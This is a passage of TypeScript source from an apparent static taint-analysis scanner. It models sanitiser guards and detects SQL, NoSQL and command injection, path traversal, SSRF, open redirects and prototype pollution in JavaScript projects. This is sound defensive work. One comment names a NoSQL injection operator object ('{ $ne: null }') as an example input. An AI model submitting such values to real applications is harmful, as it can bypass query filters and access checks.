    const fn = node.type === 'FunctionDeclaration' ? node : node.type === 'VariableDeclarator' ? unwrapTsExpr(node.init as AstNode | undefined) : undefined;
    const name = (node.id as AstNode | undefined)?.name;
    const pattern = fn && typeof name === 'string' ? patternAsked(fn, map) : null;
    if (pattern) map.set(`${name}()`, pattern);
  });
  return map;
}

/** `const isId = (v) => typeof v === 'string' && /^[a-f0-9]{16}$/.test(v)`: the pattern a yes from this function vouches for. */
function patternAsked(fn: AstNode, regexes: ReadonlyMap<string, string>): string | null {
  // The promise of an async check is always truthy.
  if (!/^(?:FunctionDeclaration|FunctionExpression|ArrowFunctionExpression)$/.test(fn.type) || fn.async) return null;
  const param = ((fn.params as AstNode[]) ?? [])[0];
  const body = fn.body as AstNode;
  const statements = body.type === 'BlockStatement' ? (body.body as AstNode[]) : [];
  const answer = body.type !== 'BlockStatement' ? body : statements.length === 1 && statements[0].type === 'ReturnStatement' ? (statements[0].argument as AstNode) : undefined;
  const asked = (test: AstNode | undefined): string | null => {
    const t = unwrapTsExpr(test);
    if (t?.type === 'LogicalExpression' && t.operator === '&&') return asked(t.left as AstNode) ?? asked(t.right as AstNode);
    const callee = t?.type === 'CallExpression' ? (t.callee as AstNode) : undefined;
    const value = callee && getMemberName(callee) === 'test' ? unwrapTsExpr((t!.arguments as AstNode[])[0]) : undefined;
    if (value?.type !== 'Identifier' || value.name !== param.name) return null;
    const regex = unwrapTsExpr(callee!.object as AstNode);
    // With the `m` flag, `^` and `$` hold for one line only.
    if (regex?.type === 'RegExpLiteral') return String(regex.flags ?? '').includes('m') ? null : String(regex.pattern);
    return regex?.type === 'Identifier' ? regexes.get(String(regex.name)) ?? null : null;
  };
  return param?.type === 'Identifier' ? asked(answer) : null;
}

/** Names bound to a list of literals: `const OK = ['a', 'b']`, `new Set([1, 2])`, `Object.freeze([...])`. */
function extractLiteralLists(ast: AstNode): Set<string> {
  const names = new Set<string>();
  walkAst(ast, (node) => {
    if (node.type !== 'VariableDeclarator') return;
    const id = node.id as AstNode | undefined;
    const init = unwrapTsExpr(node.init as AstNode | undefined);
    if (id?.type !== 'Identifier') return;
    if (isLiteralList(init)) names.add(String(id.name));
    // `Object.keys(FILES)` and `Object.values(FILES)` of a fixed table are such lists too.
    const table = init?.type === 'ObjectExpression' ? ((init.properties as AstNode[]) ?? []) : [];
    if (table.length > 0 && table.every((p) => p.type === 'ObjectProperty' && !p.computed)) {
      names.add(`Object.keys(${String(id.name)})`);
      if (table.every((p) => isConstantLiteralNode(p.value as AstNode))) names.add(`Object.values(${String(id.name)})`);
    }
  });
  return names;
}

/** `^[a-z0-9][\w.-]*$`: no separator, and it cannot begin with a dot. */
const PLAIN_FILE_NAME = /^\^\[(?:\w-\w|\w)+\]\[(?:[\w.-]|\\[\w.-])+\](?:[*+]|\{\d+(?:,\d*)?\})\$$/;

/** `^(\d{4})-(0[1-9]|1[0-2])$`: anchored, and built only from digits, letters, `_`, `-` and classes of them. */
function isClosedPattern(pattern: string): boolean {
  // Outside a group, `|` would leave one side unanchored.
  if (/\|/.test(pattern.replace(/\([^()]*\)/g, ''))) return false;
  return /^\^(?:\\[dw]|\[(?:[\w-]|\\[dw])+\]|\((?:\?:)?|\)|\||[\w-]|\{\d+(?:,\d*)?\}|[+*?])+\$$/.test(pattern);
}

function isLiteralList(node: AstNode | undefined): boolean {
  if (!node) return false;
  if (node.type === 'ArrayExpression') {
    const elements = (node.elements as (AstNode | null)[]) ?? [];
    return elements.length > 0 && elements.every((e) => e !== null && isConstantLiteralNode(e));
  }
  const inner = (node.type === 'NewExpression' || node.type === 'CallExpression') ? (node.arguments as AstNode[] | undefined)?.[0] : undefined;
  return inner?.type === 'ArrayExpression' && isLiteralList(inner);
}

/** `(k) => ALLOWED.includes(k)`, alone or as one of several conditions that must all hold. */
function keepsListed(callback: AstNode | undefined, code: string, lists: ReadonlySet<string>): boolean {
  const fn = unwrapTsExpr(callback);
  if (fn?.type !== 'ArrowFunctionExpression' && fn?.type !== 'FunctionExpression') return false;
  const param = (fn.params as AstNode[])[0];
  const block = fn.body as AstNode;
  const statements = block.type === 'BlockStatement' ? (block.body as AstNode[]) : [];
  const kept = (test: AstNode | undefined): boolean => {
    const t = unwrapTsExpr(test);
    if (t?.type === 'LogicalExpression' && t.operator === '&&') return kept(t.left as AstNode) || kept(t.right as AstNode);
    const callee = t?.type === 'CallExpression' ? (t.callee as AstNode) : undefined;
    if (callee?.type !== 'MemberExpression' || !/^(?:includes|has)$/.test(getMemberName(callee) ?? '')) return false;
    const list = unwrapTsExpr(callee.object as AstNode);
    return (isLiteralList(list) || lists.has(nodeText(code, list))) && nodeText(code, (t!.arguments as AstNode[])[0]) === String(param?.name);
  };
  return param?.type === 'Identifier' && kept(block.type !== 'BlockStatement' ? block : statements.length === 1 && statements[0].type === 'ReturnStatement' ? (statements[0].argument as AstNode) : undefined);
}

/** `x`, `req.query.x`, `String(x)` and `x.toString()` all check the same value. */
function checkedName(code: string, node: AstNode | undefined): string | null {
  let n = unwrapTsExpr(node);
  // `ID.test(row?.id ?? '')`
  if (n?.type === 'LogicalExpression' && n.operator !== '&&' && getStringValue(n.right as AstNode) === '') n = unwrapTsExpr(n.left as AstNode);
  if (n?.type === 'CallExpression') {
    const callee = n.callee as AstNode;
    if (callee.type === 'Identifier' && callee.name === 'String') n = unwrapTsExpr((n.arguments as AstNode[])[0]);
    else if (callee.type === 'MemberExpression' && getMemberName(callee) === 'toString') n = unwrapTsExpr(callee.object as AstNode);
  }
  return n?.type === 'Identifier' || n?.type === 'MemberExpression' || n?.type === 'OptionalMemberExpression' ? nodeText(code, n).replace(/\?\./g, '.') : null;
}

/** The values whose host a `.hostname` / `.origin` expression names: `new URL(x).hostname`; `u.hostname` names both `u` and what it was built from. */
function hostSources(code: string, node: AstNode | undefined, urls?: Map<string, string>): string[] {
  const n = unwrapTsExpr(node);
  if (n?.type !== 'MemberExpression' || !/^(?:hostname|host|origin)$/.test(getMemberName(n) ?? '')) return [];
  const object = unwrapTsExpr(n.object as AstNode)!;
  if (object.type === 'NewExpression' && nodeText(code, object.callee as AstNode) === 'URL') {
    const from = checkedName(code, (object.arguments as AstNode[])[0]);
    return from ? [from] : [];
  }
  if (object.type !== 'Identifier') return [];
  const from = urls?.get(String(object.name));
  return from ? [String(object.name), from] : [String(object.name)];
}

function extractGuardFromCondition(
  code: string,
  test: AstNode | undefined,
  env: TaintEnv,
  moduleRegexes?: Map<string, string>,
  literalLists?: Set<string>,
): GuardInfo[] {
  if (!test) return [];
  const results: GuardInfo[] = [];

  const inspectSingle = (node: AstNode, negated: boolean) => {
    // Unwrap unary `!expr`
    if (node.type === 'UnaryExpression' && node.operator === '!' && node.argument) {
      inspectSingle(node.argument as AstNode, !negated);
      return;
    }

    // Handle `&&` / `||`
    if (node.type === 'LogicalExpression') {
      inspectSingle(node.left as AstNode, negated);
      inspectSingle(node.right as AstNode, negated);
      return;
    }

    // `const m = SAFE.exec(x); if (!m) return`
    if (node.type === 'Identifier') {
      const outcome = env.outcomes?.get(String(node.name));
      if (outcome?.closed) for (const varName of outcome.names) results.push({ kind: 'closed', varName, negated });
    }

    // 1. Path startsWith check: `resolvedPath.startsWith(baseDir + path.sep)` vs weak `resolvedPath.startsWith(baseDir)`
    if (node.type === 'CallExpression') {
      const callee = node.callee as AstNode | undefined;
      const args = (node.arguments as AstNode[] | undefined) || [];
      // `if (!name.match(/^\w+$/)) return` asks what `.test()` asks.
      if (callee?.type === 'MemberExpression' && getMemberName(callee) === 'match' && /^(?:RegExpLiteral|Identifier)$/.test(args[0]?.type ?? '')) {
        inspectSingle({ ...node, callee: { ...callee, object: args[0], property: { ...(callee.property as AstNode), name: 'test' } }, arguments: [callee.object as AstNode] } as AstNode, negated);
        return;
      }
      const vouched = callee?.type === 'Identifier' ? moduleRegexes?.get(`${String(callee.name)}()`) : undefined;
      if (vouched) {
        const regex = { ...callee, type: 'RegExpLiteral', pattern: vouched } as AstNode;
        inspectSingle({ ...node, callee: { ...callee, type: 'MemberExpression', computed: false, object: regex, property: { ...callee, name: 'test' } } } as AstNode, negated);
        return;
      }
      // Membership in a literal list, whatever the list is called.
      if (callee?.type === 'MemberExpression' && /^(?:includes|has)$/.test(getMemberName(callee) ?? '') && args.length >= 1) {
        const list = unwrapTsExpr(callee.object as AstNode)!;
        if (literalLists?.has(nodeText(code, list)) || isLiteralList(list)) {
          const hosts = hostSources(code, args[0], env.relativePathOf);
          for (const varName of hosts) results.push({ kind: 'fixed-host', varName, negated });
          const name = hosts.length ? null : checkedName(code, args[0]);
          if (name) results.push({ kind: 'closed', varName: name, negated });
        }
      }

      // `if (name.includes('..')) return`
      if (callee?.type === 'MemberExpression' && getMemberName(callee) === 'includes' && getStringValue(args[0]) === '..') {
        const name = checkedName(code, callee.object as AstNode);
        if (name) results.push({ kind: 'no-dotdot', varName: name, negated: !negated });
      }
      // `if (!isWithinRoot(root, target)) throw`
      if (args.length >= 2 && /(?:within|inside)(?:Root|Base|Dir|Directory|Folder|Path)?$/i.test(nodeText(code, callee)) && args[1].type === 'Identifier') {
        results.push({ kind: 'path-strong', varName: String(args[1].name), negated });
      }

      if (callee?.type === 'MemberExpression' && getMemberName(callee) === 'startsWith' && args.length >= 1) {
        const objName = checkedName(code, callee.object as AstNode);
        if (objName && !objName.includes('.')) {
          const varName = objName;
          const argStr = getStringValue(args[0]);

          // Case A: `rel.startsWith('..')` where `rel = path.relative(base, targetVar)`
          if (argStr === '..' && env.relativePathOf.has(varName)) {
            const targetVar = env.relativePathOf.get(varName)!;
            // `if (rel.startsWith('..')) return` -> negated=false means inside consequent it's UNSAFE, so early-return guards AFTER!
            results.push({ kind: 'path-strong', varName: targetVar, negated: !negated });
            return;
          }

          // `rel = path.posix.normalize(x); if (rel.startsWith('../')) throw`: normalising moves every `..` to the front.
          if (/^\.\.\/?$/.test(argStr ?? '') && new RegExp(`\\b${varName}\\s*=\\s*[^;\\n]*\\bnormalize\\(`).test(code)) {
            results.push({ kind: 'no-dotdot', varName, negated: !negated });
            return;
          }

          // Case B: `targetVar.startsWith('/')` for relative redirect
          if (argStr === '/' && env.vars.has(varName) && /['"`](?:\/\/|\\\\)['"`]/.test(code)) {
            results.push({ kind: 'redirect-relative', varName, negated });
            return;
          }

          // Case C: `resolvedPath.startsWith(...)`
          if (env.vars.has(varName)) {
            if (isSeparatorBoundPrefixExpr(code, args[0])) {
              results.push({ kind: 'path-strong', varName, negated });
            } else {
              results.push({ kind: 'path-weak', varName, negated });
            }
            return;
          }
        }
      }

      // 2. Allowlist check: `ALLOWED_HOSTS.includes(parsed.hostname)` or `ALLOWED_REFS.has(ref)`
      if (
        callee?.type === 'MemberExpression' &&
        (getMemberName(callee) === 'includes' || getMemberName(callee) === 'has') &&
        args.length >= 1
      ) {
        const objText = nodeText(code, callee.object as AstNode);
        const argNode = unwrapTsExpr(args[0]);
        const argText = nodeText(code, args[0]);
        if (/allow|whitelist|safe|trusted|valid|permitted|host|cmd|command|action|branch|ref|target|flag|mode/i.test(objText)) {
          for (const varName of env.vars.keys()) {
            if (argText === varName || argText.startsWith(`${varName}.`) || (argNode?.type === 'Identifier' && argNode.name === varName)) {
              results.push({ kind: 'cmd-validated', varName, negated });
              if (/host|origin|url|domain|allow|whitelist|safe|trusted/i.test(objText)) {
                results.push({ kind: 'ssrf-allowlist', varName, negated });
              }
            } else if (/hostname|host|origin/.test(argText) && /allow|whitelist|safe|trusted|host/i.test(objText)) {
              results.push({ kind: 'ssrf-allowlist', varName, negated });
            }
          }
        }
      }

      // 2b. Strict anchored regex allowlist check for shell safety: `/^[a-zA-Z0-9._-]+$/.test(ref)` or `SAFE_RE.test(ref)`
      if (callee?.type === 'MemberExpression' && getMemberName(callee) === 'test' && args.length >= 1) {
        const regexObj = unwrapTsExpr(callee.object as AstNode | undefined);
        const argNode = unwrapTsExpr(args[0]);
        let pattern: string | null = null;
        if (regexObj?.type === 'RegExpLiteral' && typeof regexObj.pattern === 'string') {
          pattern = regexObj.pattern;
        } else if (regexObj?.type === 'Identifier' && typeof regexObj.name === 'string') {
          pattern = env.localRegexes.get(regexObj.name) ?? moduleRegexes?.get(regexObj.name) ?? null;
        }
        if (pattern && isStrictCmdSafeRegex(pattern) && argNode?.type === 'Identifier' && typeof argNode.name === 'string') {
          results.push({ kind: 'cmd-validated', varName: argNode.name, negated });
        }
        const tested = checkedName(code, args[0]);
        // With no dot or slash in the pattern, the value cannot walk out of a directory either.
        if (pattern && isStrictCmdSafeRegex(pattern) && tested) results.push({ kind: /[./]|\\[SWD]/.test(pattern) && !PLAIN_FILE_NAME.test(pattern) ? 'safe-charset' : 'closed', varName: tested, negated });
      }

      // 2c. `/^[a-f0-9]{24}$/.test(id)`: one repeated character class with no dot or slash
      if (callee?.type === 'MemberExpression' && getMemberName(callee) === 'test' && args.length >= 1 && args[0].type === 'Identifier') {
        const source = unwrapTsExpr(callee.object as AstNode | undefined);
        const pattern = source?.type === 'RegExpLiteral' ? String(source.pattern) : source?.type === 'Identifier' ? moduleRegexes?.get(String(source.name)) : undefined;
        if (pattern && /^\^(?:\[(?:a-z|A-Z|0-9|a-f|A-F|\\d|\\w|_|-)+\]|\\d|\\w)(?:[+*]|\{\d+(?:,\d*)?\})?\$$/.test(pattern)) {
          results.push({ kind: 'confined', varName: String(args[0].name), negated });
        }
      }

      // 3. Number.isFinite(x) / Number.isInteger(x)
      const calleeText = nodeText(code, callee);
      if ((calleeText === 'Number.isFinite' || calleeText === 'Number.isInteger') && args.length >= 1 && args[0].type === 'Identifier') {
        results.push({ kind: 'sql-numeric', varName: String(args[0].name), negated });
      }
    }

    // `ObjectId.isValid(id)` and validator.js checks refuse objects.
    if (node.type === 'CallExpression' && /(?:ObjectI[dD]\.isValid|isValidObjectId|\bvalidator\.is[A-Z]\w*|\bisMongoId)$/.test(nodeText(code, node.callee as AstNode))) {
      const name = checkedName(code, (node.arguments as AstNode[])[0]);
      if (name) results.push({ kind: /ObjectI[dD]/.test(nodeText(code, node.callee as AstNode)) ? 'object-id' : 'nosql-scalar', varName: name, negated });
    }

    // `x.length > 0`: an operator object such as `{ $ne: null }` has no length.
    if (node.type === 'BinaryExpression' && /^(?:[<>]=?|[=!]==?)$/.test(String(node.operator))) {
      for (const side of [node.left, node.right] as AstNode[]) {
        const name = getMemberName(side) === 'length' ? checkedName(code, side.object as AstNode) : null;
        if (name) results.push({ kind: 'nosql-scalar', varName: name, negated: String(node.operator).startsWith('!') ? !negated : negated });
      }
    }

    // 4. `typeof x === 'string'` or `typeof x !== 'string'`
    if (node.type === 'BinaryExpression' && (node.operator === '===' || node.operator === '==' || node.operator === '!==' || node.operator === '!=')) {
      const left = node.left as AstNode | undefined;
      const right = node.right as AstNode | undefined;
      const isNotEqual = node.operator === '!==' || node.operator === '!=';

      const checkTypeof = (typeofNode: AstNode | undefined, literalNode: AstNode | undefined) => {
        if (typeofNode?.type === 'UnaryExpression' && typeofNode.operator === 'typeof') {
          const arg = typeofNode.argument as AstNode | undefined;
          const typeStr = getStringValue(literalNode);
          const typed = checkedName(code, arg);
          if (typed && typeStr) {
            const effNegated = isNotEqual ? !negated : negated;
            if (typeStr === 'string' || typeStr === 'boolean') {
              results.push({ kind: 'nosql-scalar', varName: typed, negated: effNegated });
            } else if (typeStr === 'number') {
              results.push({ kind: 'sql-numeric', varName: typed, negated: effNegated });
            }
          }
        }
      };

      checkTypeof(left, right);
      checkTypeof(right, left);

      // `if (u.origin !== 'https://app.example') return`
      for (const [side, other] of [[left, right], [right, left]]) {
        if (!other || !(getStringValue(other) !== null && getStringValue(other) !== undefined || /(?:^|\.)location\.(?:origin|host|hostname)$/.test(nodeText(code, other)))) continue;
        for (const varName of hostSources(code, side, env.relativePathOf)) results.push({ kind: 'fixed-host', varName, negated: isNotEqual ? !negated : negated });
      }
    }
  };

  inspectSingle(test, false);
  return results;
}

/** `res.setHeader('Location', url)` and `res.writeHead(302, { Location: url })` redirect as `res.redirect(url)` does. */
function locationHeaderValue(method: string | null, args: AstNode[]): AstNode | undefined {
  const isLocation = (name: string | null | undefined) => name?.toLowerCase() === 'location';
  if (/^(?:setHeader|header|set)$/.test(method ?? '') && isLocation(getStringValue(args[0]))) return args[1];
  // A 201 names the address of what was just created; nobody is sent there.
  if (method !== 'writeHead' || args[0]?.type !== 'NumericLiteral' || !/^30[12378]$/.test(String(args[0].value))) return undefined;
  const headers = args[args.length - 1];
  const entry = headers.type !== 'ObjectExpression' ? undefined : (headers.properties as AstNode[]).find((p) => p.type === 'ObjectProperty' &&
    isLocation((p.key as AstNode).type === 'Identifier' ? String((p.key as AstNode).name) : getStringValue(p.key as AstNode)));
  return entry?.value as AstNode | undefined;
}

const SERIALISED = 'Passed through JSON.stringify()';

const SQL_STATEMENT = /^\s*(?:select\b[\s\S]+\bfrom|insert\s+into|update\s+[\w.`"]+\s+set|delete\s+from)\b/i;
const RUNS_SQL = /\.(?:query|execute|raw|run|all|get|exec|prepare|each|\$queryRawUnsafe|\$executeRawUnsafe)\s*\(|\brun_?[qQ]uery\s*\(/;

/**
 * `WHERE name = '${name}'` with `name` a parameter of the function: the quotes around it are typed by hand, so a quote in the value ends
 * the string whoever the caller is. Returns the line of each such statement and the parameter.
 */
function handQuotedSql(code: string, ast: AstNode): { line: number; from: number; to: number; name: string; node: AstNode }[] {
  const found: { line: number; from: number; to: number; name: string; node: AstNode }[] = [];
  walkAst(ast, (fn) => {
    if (!/^(?:FunctionDeclaration|FunctionExpression|ArrowFunctionExpression|ObjectMethod|ClassMethod|ClassPrivateMethod)$/.test(fn.type)) return;
    const body = nodeText(code, fn.body as AstNode);
    if (!RUNS_SQL.test(body)) return;
    const changed = new Set<string>();
    walkAst(fn.body, (n) => { if (n.type === 'AssignmentExpression') changed.add(nodeText(code, n.left as AstNode)); });
    const params = new Set(((fn.params as AstNode[]) ?? []).flatMap((p) => {
      const id = (p.type === 'AssignmentPattern' ? p.left : p) as AstNode;
      // A number, a date or a closed list of words cannot hold a quote.
      const type = nodeText(code, id.typeAnnotation as AstNode);
      return id.type === 'Identifier' && (!type || /^:\s*(?:string|any|unknown)\b/.test(type)) ? [String(id.name)] : [];
    }).filter((name) => !changed.has(name) && !new RegExp(`\\b${name}\\s*\\.(?:replace|test|match)|(?:escape|includes|has|test|valid|assert|check|sanitize)\\w*\\([^)]*\\b${name}\\b|typeof\\s+${name}\\b`, 'i').test(body)));
    if (params.size === 0) return;
    walkAst(fn.body, (n, parent) => {
      let parts: (string | AstNode)[] = [];
      if (n.type === 'TemplateLiteral' && parent?.type !== 'TaggedTemplateExpression') {
        const quasis = n.quasis as AstNode[];
        const values = n.expressions as AstNode[];
        parts = quasis.flatMap((q, i) => [String((q.value as { cooked?: string }).cooked ?? ''), ...(values[i] ? [values[i]] : [])]);
      } else if (n.type === 'BinaryExpression' && n.operator === '+' && !(parent?.type === 'BinaryExpression' && parent.operator === '+')) {
        const flatten = (x: AstNode): void => {
          if (x.type === 'BinaryExpression' && x.operator === '+') { flatten(x.left as AstNode); flatten(x.right as AstNode); }
          else parts.push(getStringValue(x) ?? x);
        };
        flatten(n);
      }
      if (typeof parts[0] !== 'string' || !SQL_STATEMENT.test(parts.map((x) => (typeof x === 'string' ? x : '?')).join(''))) return;
      const hit = parts.findIndex((x, i) => typeof x !== 'string' && x.type === 'Identifier' && params.has(String(x.name))
        && /'%?$/.test(String(parts[i - 1])) && typeof parts[i + 1] === 'string' && /^%?'/.test(String(parts[i + 1])));
      if (hit > 0) found.push({ line: nodeLine(n), from: nodeLine(fn), to: nodeLine(fn) + nodeText(code, fn).split('\n').length, name: String((parts[hit] as AstNode).name), node: n });
    });
  });
  return found;
}

function applyGuardToEnv(env: TaintEnv, guard: GuardInfo): void {
  const contexts: SanitizerContext[] | null = guard.kind === 'closed' ? ALL_CONTEXTS
    : guard.kind === 'nosql-scalar' ? ['nosql']
    : guard.kind === 'object-id' ? ['nosql', 'log']
    : guard.kind === 'safe-charset' ? ['sql', 'nosql', 'cmd', 'redirect', 'html', 'code', 'log']
      : guard.kind === 'fixed-host' ? ['ssrf', 'redirect'] : null;
  const tv = env.vars.get(guard.varName);
  // What holds for the object holds for the fields kept apart from it.
  const forFields = contexts ?? (guard.kind === 'redirect-relative' ? ['redirect'] : guard.kind === 'ssrf-allowlist' ? ['ssrf'] : []) as SanitizerContext[];
  for (const [field, held] of env.props.get(guard.varName) ?? []) env.props.get(guard.varName)!.set(field, seal(cloneTaint(held), forFields));
  if (contexts) {
    if (tv) env.vars.set(guard.varName, seal(cloneTaint(tv), contexts));
    else if (guard.varName.includes('.')) (env.checked ??= new Map()).set(guard.varName, contexts);
    return;
  }
  if (!tv) return;
  const updated = cloneTaint(tv);
  if (guard.kind === 'path-strong') {
    updated.pathState.hasSeparatorBoundaryCheck = true;
    updated.sanitizedFor.add('path');
  } else if (guard.kind === 'no-dotdot') {
    updated.pathState.noDotDot = true;
  } else if (guard.kind === 'path-weak') {
    updated.pathState.hasWeakPrefixCheckOnly = true;
  } else if (guard.kind === 'sql-numeric') {
    updated.sanitizedFor.add('nosql');
    updated.sanitizedFor.add('sql');
    updated.sanitizedFor.add('cmd');
  } else if (guard.kind === 'ssrf-allowlist') {
    updated.sanitizedFor.add('ssrf');
  } else if (guard.kind === 'redirect-relative') {
    updated.sanitizedFor.add('redirect');
  } else if (guard.kind === 'cmd-validated') {
    updated.sanitizedFor.add('cmd');
  } else if (guard.kind === 'confined') {
    for (const ctx of ['path', 'sql', 'nosql', 'cmd', 'redirect', 'html'] as const) updated.sanitizedFor.add(ctx);
    updated.pathState.hasSeparatorBoundaryCheck = true;
  }
  env.vars.set(guard.varName, updated);
}

/** `Audit.find = async function (filter) {...}` in the project's own module, which is not a Mongo model. */
function definesMethod(code: string | undefined, object: string, method: string): boolean {
  return !!code && !/\b(?:mongoose|mongodb)\b/i.test(code) && new RegExp(`\\b${object.replace(/\W/g, '\\$&')}\\.${method}\\s*=(?!=)`).test(code);
}

/** Names handed to a call that reads as a validator: `validate(schema, input)`, `schema.validate(req.body)`. */
function validatedNames(code: string, node: AstNode | undefined): string[] {
  const names: string[] = [];
  walkAst(node, (n) => {
    if (n.type !== 'CallExpression' || !/valid|schema/i.test(nodeText(code, n.callee as AstNode))) return;
    for (const a of n.arguments as AstNode[]) names.push(checkedName(code, a) ?? '');
  });
  return names.filter(Boolean);
}

/** A schema fixes the type of each field, so no operator object is left in what was checked or in what it was built from. */
function applyValidation(env: TaintEnv, names: string[]): void {
  const checked = (env.checked ??= new Map());
  const covers = (text: string) => names.some((n) => text === n || text.startsWith(`${n}.`));
  for (const name of names) {
    checked.set(name, ['nosql']);
    for (const tv of env.props.get(name)?.values() ?? []) if (/\.\w+\./.test(tv.sourceSnippet)) checked.set(tv.sourceSnippet, ['nosql']);
  }
  for (const [name, tv] of env.vars) if (covers(name) || covers(tv.sourceSnippet)) tv.sanitizedFor.add('nosql');
  for (const [name, fields] of env.props) for (const tv of fields.values()) if (covers(name) || covers(tv.sourceSnippet)) tv.sanitizedFor.add('nosql');
}

/** Fields an express-validator chain turns into strings or numbers: `body('name').trim().escape()`. */
function coercedFields(code: string): string[] {
  const chains = /\b(?:body|check|query|cookie)\(\s*['"]([\w.]+)['"][^()]*\)((?:\s*\.\s*\w+\((?:[^()]|\([^()]*\))*\))+)/g;
  return [...code.matchAll(chains)].filter((m) => /\.(?:trim|escape|isString|toLowerCase|toUpperCase|normalizeEmail|toInt|toFloat|toBoolean|toDate)\(/.test(m[2]))
    .flatMap((m) => [`req.body.${m[1]}`, `req.query.${m[1]}`]);
}

/** `for (k in src) isObject(src[k]) ? merge(dst[k], src[k]) : dst[k] = src[k]` with no look at the key. */
function isUncheckedDeepMerge(code: string, fn: { name: string; params: AstNode[]; body: AstNode }): boolean {
  const text = nodeText(code, fn.body);
  if (fn.params.length < 2 || !fn.name || !new RegExp(`\\b${fn.name}\\s*\\(`).test(text)) return false;
  if (/__proto__|['"]constructor['"]|Object\.create\(null\)|new Map\b/.test(text)) return false;
  return /\bfor\s*\([^)]*\bin\b|Object\.(?:keys|entries)\(/.test(text) && /\w\[\w+\]\s*=[^=]/.test(text);
}

function getPropertyTaintOrWhole(
  res: EvalResult,
  sinkCtx: SanitizerContext,
): { taint: TaintValue; propName?: string } | null {
  if (res.value && !res.value.sanitizedFor.has(sinkCtx)) {
    return { taint: res.value };
  }
  if (res.props) {
    for (const [k, tv] of res.props.entries()) {
      if (!tv.sanitizedFor.has(sinkCtx)) {
        return { taint: tv, propName: k };
      }
    }
  }
  return null;
}

function isUnsanitizedFor(tv: TaintValue | null, ctx: SanitizerContext): tv is TaintValue {
  return tv !== null && !tv.sanitizedFor.has(ctx);
}

function recordRuntimeBudget(budget: AnalysisBudget, reason: string): void {
  if (!budget.budgetExhaustedReasons.includes(reason)) {
    budget.budgetExhaustedReasons.push(reason);
  }
}

function isBudgetExhausted(budget: AnalysisBudget): boolean {
  if (budget.abortSignal?.aborted) {
    budget.cancelled = true;
    recordRuntimeBudget(budget, 'Cross-file taint analysis cancelled via AbortSignal');
    return true;
  }
  if (Date.now() - budget.startMs > budget.maxAnalysisMs) {
    recordRuntimeBudget(
      budget,
      `Cross-file analysis time budget (${budget.maxAnalysisMs}ms) exceeded; remaining paths skipped`,
    );
    return true;
  }
  if (budget.taintStepsEvaluated >= budget.maxTaintSteps) {
    recordRuntimeBudget(
      budget,
      `Cross-file taint step budget (${budget.maxTaintSteps} steps) exceeded; remaining expressions skipped`,
    );
    return true;
  }
  return false;
}

export function runLayer3SourceToSink(
  files: IngestedFile[],
  mode: ScanMode,
  budgetOverrides?: Partial<CrossFileAnalysisBudget>,
): Layer3Result {
  const totalStartMs = Date.now();
  const effectiveBudget: CrossFileAnalysisBudget = {
    ...DEFAULT_CROSS_FILE_BUDGET,
    ...budgetOverrides,
  };
  const detections: RawDetection[] = [];
  const emittedKeys = new Set<string>();
  const provenSanitizedDomSinks = new Set<string>();
  /** Code and deserialization sinks reached only by values proven harmless. */
  const provenSafeSinks = new Set<string>();
  const moduleCpBindingsCache = new Map<string, ModuleChildProcessBindings>();
  const moduleRegexCache = new Map<string, Map<string, string>>();
  const moduleListCache = new Map<string, Set<string>>();
  const getModLists = (m: ParsedModule): Set<string> => {
    let cached = moduleListCache.get(m.file.path);
    if (!cached) moduleListCache.set(m.file.path, (cached = extractLiteralLists(m.ast)));
    return cached;
  };
  const graph: ProjectTaintGraph = buildProjectTaintGraph(files, effectiveBudget);
  const flatQuery = files.some((f) => /\.[cm]?[jt]s$/i.test(f.path) && !isNotShipped(f.path) && /\.set\(\s*['"]query parser['"]\s*,\s*(?:['"]simple['"]|false)\s*\)/.test(f.content));
  const shipped = files.filter((f) => /\.[cm]?[jt]s$/i.test(f.path) && !isNotShipped(f.path));
  /** `app.use(mongoSanitize())` strips `$` operators from every request before a handler sees it. */
  const stripsOperators = shipped.some((f) => /express-mongo-sanitize/.test(f.content) && /\.use\(\s*(?:mongoSanitize|sanitize|expressMongoSanitize)\w*\(/.test(f.content));
  const usesMongoose = shipped.some((f) => /['"]mongoose['"]/.test(f.content));
  let filesAnalyzed = 0;

  const getModCpBindings = (m: ParsedModule): ModuleChildProcessBindings => {
    let cached = moduleCpBindingsCache.get(m.file.path);
    if (!cached) {
      cached = extractChildProcessBindings(m.ast, m.file.content);
      moduleCpBindingsCache.set(m.file.path, cached);
    }
    return cached;
  };

  const getModRegexes = (m: ParsedModule): Map<string, string> => {
    let cached = moduleRegexCache.get(m.file.path);
    if (!cached) {
      cached = extractModuleRegexLiterals(m.ast);
      moduleRegexCache.set(m.file.path, cached);
      for (const [name, imp] of m.imports) {
        const from = graph.modulesByPath.get(imp.targetFilePath);
        const pattern = from && from !== m ? getModRegexes(from).get(`${imp.importedName}()`) : undefined;
        if (pattern) cached.set(`${name}()`, pattern);
      }
    }
    return cached;
  };

  const hasAuth = usesAuthentication(files.map((f) => f.content));
  /** Names given to `graphqlHTTP({ rootValue })`, often an object from another file. */
  const recordGuards = guardsOfRecords(files.map((f) => f.content));
  const graphqlRoots = new Set(files.flatMap((f) => [...f.content.matchAll(/\brootValue(?:\s*:\s*(?:[\w$]+\.)*([\w$]+))?\s*[,}\n]/g)].map((m) => m[1] ?? 'rootValue')));
  const taintStartMs = Date.now();
  const budget: AnalysisBudget = {
    callInvocations: 0,
    crossFileCallInvocations: 0,
    taintStepsEvaluated: 0,
    functionsAnalyzed: 0,
    flowsSkippedDueToBudgets: 0,
    findingsSuppressedBySanitizer: 0,
    cmdiAnalysisDurationMs: 0,
    maxCalls: effectiveBudget.maxCallEdges,
    maxDepth: effectiveBudget.maxCallDepth,
    maxTaintSteps: effectiveBudget.maxTaintSteps,
    maxAnalysisMs: effectiveBudget.maxAnalysisMs,
    startMs: totalStartMs,
    abortSignal: effectiveBudget.abortSignal,
    budgetExhaustedReasons: [...graph.metrics.budgetExhaustedReasons],
    cancelled: graph.metrics.cancelled,
  };

  const emitOnce = (det: RawDetection) => {
    const key = `${det.file}::${det.vulnFamily}::${det.sinkKey || det.line}`;
    if (emittedKeys.has(key)) return;
    emittedKeys.add(key);
    detections.push(det);
  };

  const makeFinalSteps = (
    tv: TaintValue,
    sinkLabel: string,
    sinkFile: IngestedFile,
    sinkLine: number,
    sinkSnippet: string,
  ): TaintStep[] => {
    const steps: TaintStep[] = [...tv.steps];
    steps.push({
      role: 'sink',
      label: sinkLabel,
      file: sinkFile.path,
      line: sinkLine,
      snippet: sinkSnippet.trim().slice(0, 140),
    });
    return steps;
  };

  const emitFinding = (
    ruleId: string,
    vulnFamily: string,
    cweId: string,
    severity: 'Critical' | 'High' | 'Medium',
    title: string,
    fix: string,
    tv: TaintValue,
